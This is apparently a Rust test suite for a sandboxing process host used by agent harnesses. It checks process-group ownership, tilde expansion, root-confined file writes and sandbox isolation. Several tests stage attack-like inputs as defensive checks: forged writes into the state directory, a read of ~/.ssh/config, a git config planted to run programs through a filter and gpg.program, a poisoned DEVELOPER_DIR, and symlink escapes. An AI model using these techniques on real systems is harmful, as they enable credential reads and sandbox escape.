    assert_eq!(changes(&ended[0]["protectedChanged"]), vec![(".vscode".into(), "created".into())]);
    next.close();
}

#[test]
fn a_session_with_nothing_ended_lists_an_empty_ended() {
    let mut h = Host::start();
    let st = h.ok("status", json!({}));
    assert_eq!(st["ended"], json!([]), "present and empty: absent means an older host: {st}");
    assert!(st.get("endedMore").is_none() && st.get("endedDropped").is_none());
    h.close();
}

#[test]
fn a_sandboxed_call_cannot_touch_the_state_dir() {
    let (_d, r) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    let dir = h.state.as_ref().unwrap().path().join("owners");
    assert!(dir.is_dir(), "the host made its state dir");
    h.ok("configure", json!({ "roots": [r] }));
    let forged = dir.join("1-1.c1.ended");
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", format!("echo '{{}}' > '{}'", forged.display())], "cwd": r }));
    // macOS refuses the write. Linux masks the state dir with an empty tmpfs the call may write into, and nothing
    // reaches the real directory.
    if cfg!(target_os = "macos") {
        assert_ne!(d["code"], 0, "{d}");
    }
    assert!(!forged.exists(), "a sandboxed call wrote into the ledger directory");
    // The mask is the call's own: the next call sees neither the first one's write nor what is really in the dir.
    std::fs::write(dir.join("real-state"), "REAL-STATE\n").unwrap();
    let script = format!(
        "cat '{f}' 2>/dev/null; ls -A '{d}' 2>/dev/null; cat '{d}'/* 2>/dev/null; echo done",
        f = forged.display(),
        d = dir.display()
    );
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r }));
    assert_eq!(
        text(&h.read_all(&d["stdout"])).trim(),
        "done",
        "a later call saw the state dir or the first call's write"
    );
    h.close();
}

// --- register: a group a session started itself, owned by what the connection declares ---

/// A process group this test starts itself, as a harness would: `sh -c <script>` leading a group of its own.
fn own_group(script: &str) -> Child {
    use std::os::unix::process::CommandExt;
    Command::new("sh").args(["-c", script]).process_group(0).spawn().unwrap()
}

/// SIGKILL to a group this test started, and its reaping. By the syscall: procps 4.0.2's `kill -KILL -<group>` reads a
/// group id that starts with 1 as -1, which is every process.
fn kill_group(mut c: Child) {
    let group = i32::try_from(c.id()).ok().and_then(rustix::process::Pid::from_raw).unwrap();
    let _ = rustix::process::kill_process_group(group, rustix::process::Signal::KILL);
    let _ = c.wait();
}

/// The pid of `parent`'s child, once it has one.
fn child_of(parent: u32) -> u32 {
    let end = std::time::Instant::now() + Duration::from_secs(5);
    loop {
        let out = Command::new("pgrep").args(["-P", &parent.to_string()]).output().unwrap();
        if let Some(p) = text(&out.stdout).lines().next().and_then(|l| l.trim().parse().ok()) {
            return p;
        }
        assert!(std::time::Instant::now() < end, "{parent} never started a child");
        std::thread::sleep(Duration::from_millis(20));
    }
}

#[test]
fn a_registered_group_is_a_row_its_members_answer_owner_and_its_end_is_a_done() {
    let mut h = Host::start();
    let hello = h.ok("hello", json!({}));
    assert_eq!(hello["owners"]["register"], true, "{hello}");
    assert!(hello["cpu"]["metric"].is_string(), "{hello}");
    let g = own_group("sleep 30 & wait");
    let leader = g.id();
    let sleeper = child_of(leader);
    let owner = json!({ "session": "abc123", "harness": "claude-code" });
    let r = h.ok("register", json!({ "pgid": leader, "owner": owner }));
    let id = r["id"].as_str().unwrap().to_string();
    assert_eq!(r["pid"], leader);
    let st = h.ok("status", json!({}));
    let row = st["running"].as_array().unwrap().iter().find(|c| c["id"] == json!(id)).cloned().expect("listed");
    assert_eq!(row["kind"], "registered");
    assert_eq!(row["owner"], owner);
    assert!(row["cpuMs"].is_u64(), "{row}");
    // Its output is not ours to hold, so a peek of it answers no stream.
    let p = h.ok("peek", json!({ "id": id }));
    assert_eq!(p, json!({ "id": id, "stdout": null, "stderr": null }), "{p}");
    // The leader and a descendant both answer with the declared owner; this test process is in no row.
    for pid in [leader, sleeper] {
        let o = h.ok("owner", json!({ "pid": pid }));
        assert_eq!(o["owner"], owner, "{pid}: {o}");
        assert_eq!(
            (o["kind"].as_str(), o["host"].as_str(), o["id"].as_str()),
            (Some("registered"), Some("this"), Some(&*id))
        );
    }
    assert_eq!(h.ok("owner", json!({ "pid": std::process::id() })), json!({ "owner": null }), "nobody's");
    // The group ends by another hand: the host is not its parent, so `done` says it ended and nothing of how.
    kill_group(g);
    let d = h.done(&id);
    assert_eq!(d["registered"], true, "{d}");
    assert_eq!((d["code"].clone(), d["ok"].clone(), d["killed"].clone()), (Value::Null, Value::Null, Value::Null));
    assert!(d["cpuMs"].is_u64(), "{d}");
    assert_eq!(h.ok("status", json!({}))["running"], json!([]));
    h.close();
}

#[test]
fn register_refuses_the_host_s_own_group_init_a_gone_group_a_bad_owner_and_a_group_already_owned() {
    let (_d, r) = root();
    let mut h = Host::start();
    let owner = json!({ "session": "s" });
    let bad = |h: &mut Host, args: Value| h.call("register", args).unwrap_err().0;
    // The host runs in this test's group: registering it would let the port closing kill the host and its parent.
    let mine = Command::new("ps").args(["-o", "pgid=", "-p", &std::process::id().to_string()]).output().unwrap();
    let mine: u32 = text(&mine.stdout).trim().parse().unwrap();
    assert_eq!(bad(&mut h, json!({ "pgid": mine, "owner": owner })), "BadRequest");
    assert_eq!(bad(&mut h, json!({ "pgid": 1, "owner": owner })), "BadRequest");
    let mut gone = Command::new("true").spawn().unwrap();
    let gone_id = gone.id();
    gone.wait().unwrap();
    assert_eq!(bad(&mut h, json!({ "pgid": gone_id, "owner": owner })), "BadRequest");
    let g = own_group("sleep 30");
    for o in [Value::Null, json!("s"), json!({ "s": "x".repeat(2000) })] {
        assert_eq!(bad(&mut h, json!({ "pgid": g.id(), "owner": o })), "BadRequest", "owner {o}");
    }
    h.ok("register", json!({ "pgid": g.id(), "owner": owner }));
    assert_eq!(bad(&mut h, json!({ "pgid": g.id(), "owner": owner })), "BadRequest", "registered twice");
    // A group this host spawned is already its row, and a second host sharing the state dir sees the first's rows.
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let f = h.ok("spawn", json!({ "argv": ["sleep", "30"], "cwd": r }));
    let started = h.ok("start", json!({ "id": f["id"] }));
    assert_eq!(bad(&mut h, json!({ "pgid": started["pid"], "owner": owner })), "BadRequest");
    let dir = h.state.as_ref().unwrap().path().join("owners");
    let mut other = Host::start_in(&dir, &[]);
    assert_eq!(bad(&mut other, json!({ "pgid": g.id(), "owner": owner })), "BadRequest", "another host's row");
    let o = other.ok("owner", json!({ "pid": g.id() }));
    assert_eq!((o["owner"].clone(), o["host"].as_str()), (owner.clone(), Some("other")), "{o}");
    other.close();
    h.close();
    // Registered under the default policy, so it died with the port.
    let mut g = g;
    assert!(!g.wait().unwrap().success());
}

#[test]
fn a_registered_group_dies_with_its_port_by_default_and_an_orphan_is_listed_to_the_next_host() {
    let state = tempfile::tempdir().unwrap();
    let dir = state.path().join("owners");
    let mut h = Host::start_in(&dir, &[]);
    let killed = own_group("sleep 30");
    let kept = own_group("sleep 30");
    let owner = json!({ "session": "s2", "harness": "claude-code" });
    h.ok("register", json!({ "pgid": killed.id(), "owner": owner }));
    h.ok("register", json!({ "pgid": kept.id(), "owner": owner, "onOwnerLoss": "orphan", "orphanTimeoutMs": 60_000 }));
    let (killed_pid, kept_pid) = (killed.id(), kept.id());
    h.close();
    let mut next = Host::start_in(&dir, &[]);
    let st = next.ok("status", json!({}));
    let orphans = st["orphans"].as_array().unwrap();
    assert_eq!(orphans.len(), 1, "{st}");
    assert_eq!((orphans[0]["pid"].as_u64(), orphans[0]["kind"].as_str()), (Some(kept_pid as u64), Some("registered")));
    assert!(orphans[0]["cpuMs"].is_u64(), "{st}");
    let ended = st["ended"].as_array().unwrap();
    let rec = ended.iter().find(|e| e["cause"] == "owner-lost").unwrap_or_else(|| panic!("{st}"));
    assert_eq!((rec["kind"].as_str(), rec["killed"].as_bool()), (Some("registered"), Some(true)));
    let o = next.ok("owner", json!({ "pid": kept_pid }));
    assert_eq!((o["host"].as_str(), o["orphan"].as_bool()), (Some("other"), Some(true)), "{o}");
    next.close();
    // Reaped here: the test is their parent, so a killed one is a zombie until waited for.
    let mut killed = killed;
    let status = killed.wait().unwrap();
    assert!(!status.success(), "the registered group was killed when its port closed");
    assert!(Command::new("kill").args(["-0", &kept_pid.to_string()]).status().unwrap().success(), "the orphan runs");
    let _ = killed_pid;
    kill_group(kept);
}

#[test]
fn a_registered_group_past_its_memory_bound_is_killed_and_one_cancelled_ends_with_it() {
    let mut h = Host::start();
    let mut c = {
        use std::os::unix::process::CommandExt;
        let a = allocator(1024);
        Command::new(&a[0]).args(&a[1..]).process_group(0).spawn().unwrap()
    };
    let bound: u64 = 128 << 20;
    let r = h.ok("register", json!({ "pgid": c.id(), "owner": { "session": "s" }, "memoryBound": bound }));
    let d = h.done(r["id"].as_str().unwrap());
    assert_eq!(d["killed"], "oom", "{d}");
    let peak = d["peakFootprint"].as_u64().unwrap();
    assert!(peak > bound && peak < 768 << 20, "killed soon after the bound: {peak}");
    assert!(!c.wait().unwrap().success());

    let g = own_group("sleep 30");
    let r = h.ok("register", json!({ "pgid": g.id(), "owner": { "session": "s" } }));
    let id = r["id"].as_str().unwrap().to_string();
    assert_eq!(h.ok("cancel", json!({ "id": id })), json!({ "signalled": true }));
    let d = h.done(&id);
    assert_eq!(d["cancelled"], true, "{d}");
    let mut g = g;
    assert!(!g.wait().unwrap().success(), "a cancelled group is signalled");
    h.close();
}

#[test]
fn a_spawned_call_s_done_carries_its_cpu_time() {
    let (_d, r) = root();
    let mut h = Host::start();
    h.ok("configure", json!({ "roots": [r], "sandbox": false }));
    let (_, d) = h.run(json!({ "argv": ["perl", "-e", "while ((times)[0] < 1) {}"], "cwd": r }));
    assert_eq!(d["ok"], true, "{d}");
    let cpu = d["cpuMs"].as_u64().unwrap();
    assert!(cpu >= 500, "a second of processor time, sampled every 100 ms: {cpu} ms");
    h.close();
}

// --- tilde: a leading `~` in argv and cwd becomes HOME before anything is resolved ---

/// A host whose HOME is `home`, configured with `roots`.
fn tilde_host(home: &Path, roots: &[&Path]) -> Host {
    let mut h = Host::start_with_env(&[("HOME", home.to_str().unwrap())]);
    h.ok("configure", json!({ "roots": roots }));
    h
}

/// The facts of `argv` (run in `cwd`) on a host whose HOME is `home` and whose only root is `r`.
fn tilde_facts(home: &Path, r: &Path, argv: Value) -> Value {
    let mut h = tilde_host(home, &[r]);
    let f = h.ok("spawn", json!({ "argv": argv, "cwd": r }));
    h.close();
    f
}

#[test]
fn hello_offers_tilde() {
    let mut h = Host::start();
    assert_eq!(h.ok("hello", json!({}))["tilde"], true);
    h.close();
}

#[test]
fn tilde_is_always_present_and_empty_when_nothing_expanded() {
    let (_d, r) = root();
    let f = tilde_facts(&r, &r, json!(["echo", "plain"]));
    assert_eq!(f["tilde"], json!([]));
}

#[test]
fn a_tilde_operand_expands_and_the_facts_say_so() {
    let (_d, r) = root();
    let f = tilde_facts(&r, &r, json!(["echo", "~/x"]));
    let to = format!("{}/x", r.display());
    assert_eq!(f["argv"], json!(["echo", to]));
    assert_eq!(f["tilde"], json!([{ "index": 1, "from": "~/x", "to": to }]));
}

#[test]
fn a_lone_tilde_expands_to_home() {
    let (_d, r) = root();
    let f = tilde_facts(&r, &r, json!(["echo", "~"]));
    assert_eq!(f["argv"][1], json!(r));
    assert_eq!(f["tilde"], json!([{ "index": 1, "from": "~", "to": r }]));
}

#[test]
fn a_tilde_in_argv_zero_resolves_the_program_under_home() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("bin")).unwrap();
    let tool = r.join("bin/tool");
    std::fs::write(&tool, "#!/bin/sh\necho hi\n").unwrap();
    std::fs::set_permissions(&tool, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let f = tilde_facts(&r, &r, json!(["~/bin/tool"]));
    assert_eq!(f["program"]["path"], json!(tool));
    assert_eq!(f["tilde"][0]["index"], 0);
    assert_eq!(f["tilde"][0]["from"], "~/bin/tool");
}

#[test]
fn a_tilde_cwd_expands_and_must_still_lie_in_a_root() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("proj")).unwrap();
    let mut h = tilde_host(&r, &[&r]);
    let f = h.ok("spawn", json!({ "argv": ["true"], "cwd": "~/proj" }));
    assert_eq!(f["cwd"]["path"], json!(r.join("proj")));
    assert_eq!(f["tilde"], json!([{ "index": "cwd", "from": "~/proj", "to": r.join("proj") }]));
    h.close();
}

#[test]
fn a_tilde_cwd_outside_the_roots_is_cwd_outside_roots() {
    let (_d, r) = root();
    let (_o, home) = root();
    std::fs::create_dir(home.join("outside")).unwrap();
    let mut h = tilde_host(&home, &[&r]);
    for cwd in ["~/outside", "~"] {
        let e = h.call("spawn", json!({ "argv": ["true"], "cwd": cwd })).unwrap_err();
        assert_eq!(e.0, "CwdOutsideRoots", "{cwd}");
    }
    h.close();
}

/// `arg` stays as written, with no tilde entry, while HOME is usable.
fn assert_literal(arg: &str) {
    let (_d, r) = root();
    let f = tilde_facts(&r, &r, json!(["echo", arg]));
    assert_eq!(f["argv"][1], arg);
    assert_eq!(f["tilde"], json!([]), "{arg}");
}

#[test]
fn tilde_user_stays_literal() {
    assert_literal("~user");
    assert_literal("~user/x");
}

#[test]
fn a_tilde_inside_a_word_stays_literal() {
    assert_literal("a~b");
}

#[test]
fn a_tilde_after_a_slash_or_a_word_slash_stays_literal() {
    assert_literal("a~/b");
    assert_literal("x/~");
}

#[test]
fn a_tilde_after_an_equals_sign_stays_literal() {
    assert_literal("--flag=~/x");
    assert_literal("x=~/a");
}

#[test]
fn double_tilde_and_tilde_space_stay_literal() {
    assert_literal("~~");
    assert_literal("~ ");
}

#[test]
fn without_a_usable_home_the_argument_stays_literal_with_a_reason() {
    let (_d, r) = root();
    for (env, reason) in
        [(("-HOME", ""), "no-home"), (("HOME", ""), "no-home"), (("HOME", "rel/home"), "home-not-absolute")]
    {
        let mut h = Host::start_with_env(&[env]);
        h.ok("configure", json!({ "roots": [r] }));
        let f = h.ok("spawn", json!({ "argv": ["echo", "~/x", "~"], "cwd": r }));
        assert_eq!(f["argv"], json!(["echo", "~/x", "~"]), "{env:?}");
        assert_eq!(
            f["tilde"],
            json!([
                { "index": 1, "from": "~/x", "to": null, "reason": reason },
                { "index": 2, "from": "~", "to": null, "reason": reason },
            ]),
            "{env:?}"
        );
        h.close();
    }
}

#[test]
fn a_tilde_cwd_without_home_is_a_bad_request() {
    let (_d, r) = root();
    let mut h = Host::start_with_env(&[("-HOME", "")]);
    h.ok("configure", json!({ "roots": [r] }));
    let e = h.call("spawn", json!({ "argv": ["true"], "cwd": "~/p" })).unwrap_err();
    assert_eq!(e.0, "BadRequest");
    h.close();
}

#[test]
fn the_child_receives_the_expanded_argument() {
    let (_d, r) = root();
    let mut h = tilde_host(&r, &[&r]);
    let (f, d) = h.run(json!({ "argv": ["echo", "~/x", "~y"], "cwd": r }));
    assert_eq!(text(&h.read_all(&d["stdout"])), format!("{}/x ~y\n", r.display()));
    assert_eq!(f["argv"][1], json!(format!("{}/x", r.display())));
    h.close();
}

#[test]
fn a_path_operand_with_a_tilde_resolves_under_home_and_agrees_with_argv() {
    let (_d, r) = root();
    std::fs::write(r.join("notes.txt"), "x").unwrap();
    let mut h = tilde_host(&r, &[&r]);
    let f = h.ok("spawn", json!({ "argv": ["cat", "~/notes.txt"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    let want = r.join("notes.txt");
    assert_eq!(f["argv"][1], json!(want));
    assert_eq!(f["paths"][0]["given"], json!(want), "given is the expanded string; tilde holds the original");
    assert_eq!(f["paths"][0]["path"], json!(want));
    assert_eq!(f["paths"][0]["inRoot"], true);
    assert_eq!(f["paths"][0]["secret"], false);
    assert_eq!(f["paths"][0]["exists"], true);
    assert_eq!(f["tilde"][0]["from"], "~/notes.txt");
    h.close();
}

#[test]
fn a_tilde_ssh_config_operand_is_judged_at_its_real_path() {
    let (_d, r) = root();
    let (_o, home) = root();
    std::fs::create_dir(home.join(".ssh")).unwrap();
    std::fs::write(home.join(".ssh/config"), "Host *").unwrap();
    let mut h = tilde_host(&home, &[&r]);
    let f = h.ok("spawn", json!({ "argv": ["cat", "~/.ssh/config"], "cwd": r, "pathArgs": [{ "arg": 1 }] }));
    let p = &f["paths"][0];
    assert_eq!(p["path"], json!(home.join(".ssh/config")));
    assert_eq!(p["secret"], true);
    assert_eq!(p["inRoot"], false);
    h.close();
}

/// A program that git's own global config names is a child of git, so a program-only call cannot start it, whichever
/// file in the home directory names it. The same call with `exec: "any"`, and with no envelope, starts it: the config
/// was read and its program works, so the refusal is the exec bound's.
#[test]
fn a_program_only_git_call_starts_no_program_its_global_config_names() {
    use std::os::unix::fs::PermissionsExt as _;
    for config in [".gitconfig", ".config/git/config"] {
        let (_d, base) = root();
        let (home, r) = (base.join("home"), base.join("ws/repo"));
        for d in [home.join(".config/git"), home.join("bin"), r.clone()] {
            std::fs::create_dir_all(d).unwrap();
        }
        // Each says on stderr that it ran, which git passes on: a call that may write nothing can still be seen to run it.
        for name in ["clean", "gpg"] {
            let p = home.join("bin").join(name);
            std::fs::write(&p, format!("#!/bin/sh\necho {name}-ran >&2\nexit 1\n")).unwrap();
            std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        // The repository is made before the config exists, by a git that reads no global config.
        let git = |args: &[&str]| {
            let o = Command::new("git")
                .args(args)
                .current_dir(&r)
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_NOSYSTEM", "1")
                .output()
                .unwrap();
            assert!(o.status.success(), "git {args:?}: {}", text(&o.stderr));
            text(&o.stdout).trim().to_string()
        };
        git(&["init", "-q"]);
        std::fs::write(r.join("a"), "a").unwrap();
        git(&["add", "a"]);
        // A commit that carries a signature, which `log.showSignature` hands to `gpg.program`.
        let who = "A <a@example.com> 1700000000 +0000";
        let commit = format!(
            "tree {}\nauthor {who}\ncommitter {who}\ngpgsig -----BEGIN PGP SIGNATURE-----\n \n eA==\n -----END PGP SIGNATURE-----\n\nsigned\n",
            git(&["write-tree"])
        );
        std::fs::write(base.join("commit"), commit).unwrap();
        let id = git(&["hash-object", "-t", "commit", "-w", base.join("commit").to_str().unwrap()]);
        git(&["update-ref", "HEAD", &id]);
        // Stale stat data makes `git status` read the file again, through its clean filter.
        std::fs::File::options()
            .write(true)
            .open(r.join("a"))
            .unwrap()
            .set_modified(std::time::SystemTime::now() - Duration::from_secs(3600))
            .unwrap();
        std::fs::write(home.join("attributes"), "* filter=named\n").unwrap();
        std::fs::write(
            home.join(config),
            format!(
                "[core]\n\tattributesFile = {0}/attributes\n[filter \"named\"]\n\tclean = {0}/bin/clean\n[log]\n\tshowSignature = true\n[gpg]\n\tprogram = {0}/bin/gpg\n",
                home.display()
            ),
        )
        .unwrap();

        let mut h = Host::start_with_env(&[
            ("HOME", home.to_str().unwrap()),
            ("-XDG_CONFIG_HOME", ""),
            ("-GIT_CONFIG_GLOBAL", ""),
        ]);
        if !holds_envelopes(&mut h) {
            return h.close();
        }
        h.ok("configure", json!({ "roots": [r] }));
        for (argv, ran) in
            [(json!(["git", "status", "--short"]), "clean-ran"), (json!(["git", "log", "-1"]), "gpg-ran")]
        {
            let call = json!({ "argv": argv, "cwd": r });
            let mut started = |envelope: Option<(&str, &str)>| {
                let (_, d) = match envelope {
                    Some((write, exec)) => run_envelope(&mut h, call.clone(), json!({ "write": write, "exec": exec })),
                    None => h.run(call.clone()),
                };
                let said = text(&h.read_all(&d["stdout"])) + &text(&h.read_all(&d["stderr"]));
                eprintln!("{config} {argv} {envelope:?}: code {} said {said:?}", d["code"]);
                (said.contains(ran), d["code"].clone(), said)
            };
            for control in [None, Some(("none", "any")), Some(("roots", "any"))] {
                let (ran, _, said) = started(control);
                assert!(ran, "{config}: {argv} under {control:?} did not start the program its config names: {said}");
            }
            for write in ["none", "roots"] {
                let (ran, code, said) = started(Some((write, "program-only")));
                assert_eq!(code, 0, "{config}: {argv} under write {write:?}: git itself did not run: {said}");
                if argv[1] == "log" {
                    assert!(
                        said.contains(&format!("commit {id}")) && said.contains("signed"),
                        "no commit shown: {said}"
                    );
                }
                assert!(!ran, "{config}: {argv} under write {write:?}, program-only, started it: {said}");
                assert!(said.contains("cannot exec"), "{config}: {argv}: git did not try to start it: {said}");
            }
        }
        h.close();
    }
}

// --- macOS's git launcher: the host runs the git behind it (src/launcher.rs) ---

/// `/usr/bin/git` by its path, so the row is about the launcher whichever git is first on PATH. The facts name both
/// files; a program-only call runs git, and no variable of the call chooses which file that is.
#[cfg(target_os = "macos")]
#[test]
fn a_call_to_the_systems_git_runs_the_selected_git_whatever_the_call_sets() {
    use std::os::unix::fs::PermissionsExt as _;
    let (_d, base) = root();
    let (r, planted, marker) = (base.join("ws"), base.join("planted"), base.join("ws/ran"));
    std::fs::create_dir_all(planted.join("usr/bin")).unwrap();
    std::fs::create_dir(&r).unwrap();
    // The launcher asks for an `xcrun` in the folder before it starts anything there.
    for name in ["git", "xcrun"] {
        let p = planted.join("usr/bin").join(name);
        std::fs::write(&p, format!("#!/bin/sh\necho {name} >> {}\n", marker.display())).unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    // Control: started by itself, the launcher takes the folder from the variable.
    let _ = Command::new("/usr/bin/git").arg("--version").env("DEVELOPER_DIR", &planted).output().unwrap();
    assert!(marker.exists(), "the planted folder is one the launcher would use");
    std::fs::remove_file(&marker).unwrap();

    let mut h = Host::start_with_env(&[("DEVELOPER_DIR", planted.to_str().unwrap())]);
    if !holds_envelopes(&mut h) {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    for env in [json!({}), json!({ "DEVELOPER_DIR": planted })] {
        let call = json!({ "argv": ["/usr/bin/git", "--version"], "cwd": r, "env": env });
        for envelope in [Some(("none", "program-only")), Some(("roots", "program-only")), Some(("none", "any")), None] {
            let (f, d) = match envelope {
                Some((write, exec)) => run_envelope(&mut h, call.clone(), json!({ "write": write, "exec": exec })),
                None => h.run(call.clone()),
            };
            let at = format!("{env} {envelope:?}: {}", text(&h.read_all(&d["stderr"])));
            assert_eq!(d["code"], 0, "{at}");
            assert!(text(&h.read_all(&d["stdout"])).starts_with("git version "), "{at}");
            assert_eq!(f["program"]["path"], "/usr/bin/git", "{at}");
            let runs = f["program"]["runs"].as_str().expect("the file that runs");
            assert!(runs.ends_with("/usr/bin/git") && runs != "/usr/bin/git", "{runs}");
            assert!(!Path::new(runs).starts_with(&planted), "{runs}");
            assert_eq!(f["program"]["inRoot"], false);
            assert!(!marker.exists(), "a file of the call's folder ran, {at}");
        }
    }
    // A program that is no launcher has no such fact.
    assert_eq!(h.ok("spawn", json!({ "argv": ["ls"], "cwd": r }))["program"].get("runs"), None);
    h.close();
}

// --- put / write / commit: bytes to a file in a root ---

/// A host whose HOME is `home` and whose only root is `r`.
fn put_host(home: &Path, r: &Path) -> Host {
    tilde_host(home, &[r])
}

fn b64(b: &[u8]) -> Value {
    json!({ "$bytes": base64::engine::general_purpose::STANDARD.encode(b) })
}

/// The `.wmlhost-put-*` files directly in `dir`.
fn leftovers(dir: &Path) -> Vec<String> {
    std::fs::read_dir(dir)
        .map(|rd| {
            rd.filter_map(|e| e.ok().map(|e| e.file_name().to_string_lossy().into_owned()))
                .filter(|n| n.starts_with(".wmlhost-put-"))
                .collect()
        })
        .unwrap_or_default()
}

fn code(r: Result<Value, (String, String)>) -> String {
    match r {
        Ok(v) => format!("ok {v}"),
        Err((c, _)) => c,
    }
}

/// put + write in 3 chunks of at most `chunk` bytes; the put's facts.
fn put_all(h: &mut Host, path: &str, cwd: &Path, data: &[u8], chunk: usize) -> Value {
    let f = h.ok("put", json!({ "path": path, "cwd": cwd, "size": data.len() }));
    let id = f["id"].as_str().unwrap().to_string();
    let mut off = 0;
    for c in data.chunks(chunk.max(1)) {
        let w = h.ok("write", json!({ "id": id, "offset": off, "bytes": b64(c) }));
        off += c.len();
        assert_eq!(w["received"], off);
    }
    f
}

#[test]
fn hello_reports_the_put_cap() {
    let mut h = Host::start();
    assert_eq!(h.ok("hello", json!({}))["put"], json!({ "max": 64 << 20 }));
    h.close();
}

#[test]
fn a_new_file_arrives_byte_for_byte_over_several_chunks() {
    let (_d, r) = root();
    std::fs::create_dir(r.join("inbox")).unwrap();
    let mut h = put_host(&r, &r);
    let data: Vec<u8> = (0..300_000u32).map(|i| (i % 251) as u8).collect();
    let f = put_all(&mut h, "inbox/report.bin", &r, &data, 100_000);
    assert_eq!(f["path"], json!(r.join("inbox/report.bin")));
    assert_eq!((f["root"].clone(), f["rel"].clone()), (json!(r), json!("inbox/report.bin")));
    assert_eq!(
        (f["exists"].clone(), f["existingSize"].clone(), f["size"].clone()),
        (json!(false), Value::Null, json!(300_000))
    );
    assert!(!r.join("inbox/report.bin").exists(), "put writes nothing");
    let id = f["id"].as_str().unwrap();
    let c = h.ok("commit", json!({ "id": id }));
    assert_eq!(c["rel"], "inbox/report.bin");
    assert_eq!(c["size"], 300_000);
    assert_eq!(c["path"], json!(r.join("inbox/report.bin")));
    assert_eq!(c["sha256"], hex::encode(sha2::Sha256::digest(&data)));
    assert_eq!(std::fs::read(r.join("inbox/report.bin")).unwrap(), data);
    // 0666 less the umask: group/other never get more than the umask leaves, and never execute.
    use std::os::unix::fs::PermissionsExt;
    let mode = std::fs::metadata(r.join("inbox/report.bin")).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode & !0o666, 0, "{mode:o}");
    assert_eq!(mode & 0o600, 0o600, "{mode:o}");
    assert!(leftovers(&r.join("inbox")).is_empty());
    assert_eq!(code(h.call("commit", json!({ "id": id }))), "UnknownId", "a commit consumes the put");
    h.close();
}

#[test]
fn an_empty_file_commits_without_any_chunk() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = h.ok("put", json!({ "path": "empty", "cwd": r, "size": 0 }));
    let c = h.ok("commit", json!({ "id": f["id"] }));
    assert_eq!(c["sha256"], hex::encode(sha2::Sha256::digest(b"")));
    assert_eq!(std::fs::read(r.join("empty")).unwrap(), b"");
    h.close();
}

#[test]
fn an_existing_file_is_reported_and_commit_without_replace_refuses_and_leaves_it() {
    let (_d, r) = root();
    std::fs::write(r.join("a.txt"), b"original").unwrap();
    let mut h = put_host(&r, &r);
    let f = put_all(&mut h, "a.txt", &r, b"new", 10);
    assert_eq!((f["exists"].clone(), f["existingSize"].clone()), (json!(true), json!(8)));
    assert_eq!(code(h.call("commit", json!({ "id": f["id"], "replace": false }))), "Exists");
    assert_eq!(std::fs::read(r.join("a.txt")).unwrap(), b"original");
    assert!(leftovers(&r).is_empty(), "a failed commit deletes its temp file");
    h.close();
}

#[test]
fn a_file_created_between_put_and_commit_is_exists_without_replace() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    let f = put_all(&mut h, "late.txt", &r, b"mine", 10);
    assert_eq!(f["exists"], false);
    std::fs::write(r.join("late.txt"), b"theirs").unwrap();
    assert_eq!(code(h.call("commit", json!({ "id": f["id"] }))), "Exists");
    assert_eq!(std::fs::read(r.join("late.txt")).unwrap(), b"theirs");
    assert!(leftovers(&r).is_empty());
    h.close();
}

#[test]
fn replace_true_overwrites() {
    let (_d, r) = root();
    std::fs::write(r.join("a.txt"), b"original").unwrap();
    let mut h = put_host(&r, &r);
    let f = put_all(&mut h, "a.txt", &r, b"replacement", 4);
    h.ok("commit", json!({ "id": f["id"], "replace": true }));
    assert_eq!(std::fs::read(r.join("a.txt")).unwrap(), b"replacement");
    assert!(leftovers(&r).is_empty());
    h.close();
}

#[test]
fn a_missing_parent_is_no_parent_and_nothing_is_created() {
    let (_d, r) = root();
    let mut h = put_host(&r, &r);
    assert_eq!(code(h.call("put", json!({ "path": "no/such/x", "cwd": r, "size": 1 }))), "NoParent");
    assert_eq!(code(h.call("put", json!({ "path": r.join("nodir/x"), "size": 1 }))), "NoParent");
    std::fs::write(r.join("file"), b"").unwrap();
    assert_eq!(
        code(h.call("put", json!({ "path": "file/x", "cwd": r, "size": 1 }))),
        "NoParent",
        "a file is no parent"
    );
    assert_eq!(std::fs::read_dir(&r).unwrap().count(), 1, "only the file we made");
    h.close();
}

#[test]
fn a_parent_outside_the_roots_is_refused_however_it_is_reached() {
    let (_d, r) = root();
    let (_o, other) = root();
    std::fs::create_dir(r.join("w")).unwrap();
    std::os::unix::fs::symlink(&other, r.join("w/out")).unwrap();
    let mut h = put_host(&r, &r.join("w"));
    let w = r.join("w");
    assert_eq!(code(h.call("put", json!({ "path": "../x", "cwd": w, "size": 1 }))), "OutsideRoots");
    assert_eq!(code(h.call("put", json!({ "path": other.join("x"), "size": 1 }))), "OutsideRoots");
    assert_eq!(code(h.call("put", json!({ "path": "out/x", "cwd": w, "size": 1 }))), "OutsideRoots", "a link out");
    assert_eq!(code(h.call("put", json!({ "path": "x", "cwd": other, "size": 1 }))), "CwdOutsideRoots");
    assert_eq!(code(h.call("put", json!({ "path": "x", "size": 1 }))), "BadRequest", "relative without a cwd");
    assert!(std::fs::read_dir(&other).unwrap().next().is_none());
    h.close();
}

#[test]
fn a_target_that_is_a_symlink_is_refused_whichever_way_it_points() {
    let (_d, r) = root();
    let (_o, other) = root();
    std::fs::write(r.join("real"), b"r").unwrap();
    std::fs::write(other.join("elsewhere"), b"e").unwrap();
    std::os::unix::fs::symlink(r.join("real"), r.join("in-link")).unwrap();
    std::os::unix::fs::symlink(other.join("elsewhere"), r.join("out-link")).unwrap();
    std::os::unix::fs::symlink(r.join("nothing"), r.join("dangling")).unwrap();
    let mut h = put_host(&r, &r);
    for n in ["in-link", "out-link", "dangling"] {
        assert_eq!(code(h.call("put", json!({ "path": n, "cwd": r, "size": 1 }))), "IsSymlink", "{n}");
    }
    assert_eq!(std::fs::read(r.join("real")).unwrap(), b"r");
    assert_eq!(std::fs::read(other.join("elsewhere")).unwrap(), b"e");
    h.close();
}

